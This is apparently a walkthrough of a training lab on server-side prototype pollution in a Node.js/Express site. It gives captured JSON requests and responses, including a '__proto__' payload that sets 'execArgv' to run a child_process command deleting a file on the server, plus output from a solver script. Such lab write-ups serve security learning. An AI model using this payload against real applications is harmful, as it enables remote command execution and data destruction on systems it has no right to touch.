# Lab: Remote code execution via server-side prototype pollution

### Instructions

This lab is built on Node.js and the Express framework. It is vulnerable to server-side prototype pollution because it unsafely merges user-controllable input into a server-side JavaScript object.

Due to the configuration of the server, it's possible to pollute Object.prototype in such a way that you can inject arbitrary system commands that are subsequently executed on the server.

To solve the lab:

1. Find a prototype pollution source that you can use to add arbitrary properties to the global Object.prototype.
2. Identify a gadget that you can use to inject and execute arbitrary system commands.
3.  Trigger remote execution of a command that deletes the file /home/carlos/morale.txt.

In this lab, you already have escalated privileges, giving you access to admin functionality. You can log in to your own account with the following credentials: `wiener:peter` 

Hint:

The command execution sink is only invoked when an admin user triggers vulnerable functionality on the site. 

Note:

When testing for server-side prototype pollution, it's possible to break application functionality or even bring down the server completely. If this happens to your lab, you can manually restart the server using the button provided in the lab banner. Remember that you're unlikely to have this option when testing real websites, so you should always use caution. 

### Solution

Logging in and capturing a change address request in Burp we find the following JSON:

```json
{"address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","sessionId":"QaL7W1KdAVlGuTOcIYCEiX6QLgz26LVW"}
```

We see we can create a new property with:

```json
{"address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","sessionId":"QaL7W1KdAVlGuTOcIYCEiX6QLgz26LVW",
"__proto__":{
    "foo":"bar"
  }}
```

And it shows in the response:

```json
{"username":"wiener","firstname":"Peter","lastname":"Wiener","address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","isAdmin":true,"foo":"bar"}
```

Let's try updating this to RCE:

```json
{"address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","sessionId":"QaL7W1KdAVlGuTOcIYCEiX6QLgz26LVW",
"__proto__": {
    "execArgv":[
        "--eval=require('child_process').execSync('rm /home/carlos/morale.txt')"
    ]
}}
```

This returns:

```json
{"username":"wiener","firstname":"Peter","lastname":"Wiener","address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","isAdmin":true,"foo":"bar","execArgv":["--eval=require('child_process').execSync('rm /home/carlos/morale.txt')"]}
```

Next, in the admin panel we can click "Run maintenance jobs" which triggers the maintenance jobs and subsequently our command. With this the lab is solved.

### Python Solution

See `proto_09.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Prototype_Pollution/Proto_09_remote_code_execution_via_server-side_prototype_pollution]
└─$ python proto_09.py https://0a0900760418375b8299e39c00c3006f.web-security-academy.net/
[+] Logged in as wiener
[*] Performing prototype pollution to delete morale.txt
[+] Lab solved!
```